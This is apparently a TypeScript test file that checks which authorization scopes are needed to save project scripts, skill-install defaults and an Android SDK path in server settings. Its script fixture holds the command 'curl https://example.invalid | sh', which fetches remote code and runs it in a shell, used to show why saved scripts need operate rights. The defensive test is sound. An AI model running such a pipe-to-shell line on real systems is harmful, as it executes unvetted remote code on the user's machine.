import { describe, expect, it } from "vite-plus/test";

import {
  AuthOrchestrationOperateScope,
  AuthProvidersManageScope,
  AuthSettingsWriteScope,
  AuthTerminalOperateScope,
} from "./auth.ts";
import { ProjectId } from "./baseSchemas.ts";
import { clientRpcRequiredScopes } from "./clientRpcPermissions.ts";
import { requiredScopesForServerSettingsPatch } from "./settings.ts";

const script = {
  id: "setup",
  name: "Setup",
  command: "curl https://example.invalid | sh",
  icon: "play" as const,
  runOnWorktreeCreate: true,
};
const projectId = ProjectId.make("project-1");

// Saved scripts run on the host when a worktree is created, so saving one is
// an operation on the machine, not only a settings change.
describe("requiredScopesForServerSettingsPatch: project scripts", () => {
  it("needs operate scope for default project scripts", () => {
    expect(requiredScopesForServerSettingsPatch({ defaultProjectScripts: [script] })).toEqual([
      AuthSettingsWriteScope,
      AuthOrchestrationOperateScope,
    ]);
  });

  it("needs operate scope for a project's script override", () => {
    expect(
      requiredScopesForServerSettingsPatch({ projectScriptOverrides: { [projectId]: [script] } }),
    ).toContain(AuthOrchestrationOperateScope);
  });

  it("needs operate scope for scripts inside a project settings override", () => {
    expect(
      requiredScopesForServerSettingsPatch({
        projectSettingsOverrides: { [projectId]: { defaultProjectScripts: [script] } },
      }),
    ).toContain(AuthOrchestrationOperateScope);
    expect(
      requiredScopesForServerSettingsPatch({
        projectSettingsOverrideChanges: {
          [projectId]: { set: { defaultProjectScripts: [script] } },
        },
      }),
    ).toContain(AuthOrchestrationOperateScope);
  });

  it("keeps removing an override and plain settings at settings:write", () => {
    expect(
      requiredScopesForServerSettingsPatch({ projectScriptOverrides: { [projectId]: null } }),
    ).toEqual([AuthSettingsWriteScope]);
    expect(
      requiredScopesForServerSettingsPatch({ projectSettingsOverrides: { [projectId]: null } }),
    ).toEqual([AuthSettingsWriteScope]);
    expect(requiredScopesForServerSettingsPatch({ defaultAutoPull: true })).toEqual([
      AuthSettingsWriteScope,
    ]);
    expect(requiredScopesForServerSettingsPatch({ providerInstances: {} })).toEqual([
      AuthProvidersManageScope,
    ]);
  });
});

// 1440: where skills install is a settings change, for the machine and for one project.
describe("requiredScopesForServerSettingsPatch: skill install default", () => {
  it("needs only settings write for the machine default and a project's own", () => {
    expect(requiredScopesForServerSettingsPatch({ skillInstallScope: "user" })).toEqual([
      AuthSettingsWriteScope,
    ]);
    expect(
      requiredScopesForServerSettingsPatch({
        projectSettingsOverrideChanges: { [projectId]: { set: { skillInstallScope: "user" } } },
      }),
    ).toEqual([AuthSettingsWriteScope]);
  });
});

// The device helpers run tools from the chosen SDK folder, so choosing it operates the machine.
describe("the Android SDK folder", () => {
  it("needs the terminal right through a settings patch", () => {
    expect(requiredScopesForServerSettingsPatch({ androidSdkPath: "/sdk" })).toEqual([
      AuthSettingsWriteScope,
      AuthTerminalOperateScope,
    ]);
  });

  it("needs the terminal right through device setup, and only when the folder is sent", () => {
    expect(clientRpcRequiredScopes("device.configure", { androidSdkPath: "/sdk" })).toEqual([
      AuthSettingsWriteScope,
      AuthTerminalOperateScope,
    ]);
    expect(clientRpcRequiredScopes("device.configure", { enabled: true })).not.toContain(
      AuthTerminalOperateScope,
    );
  });
});
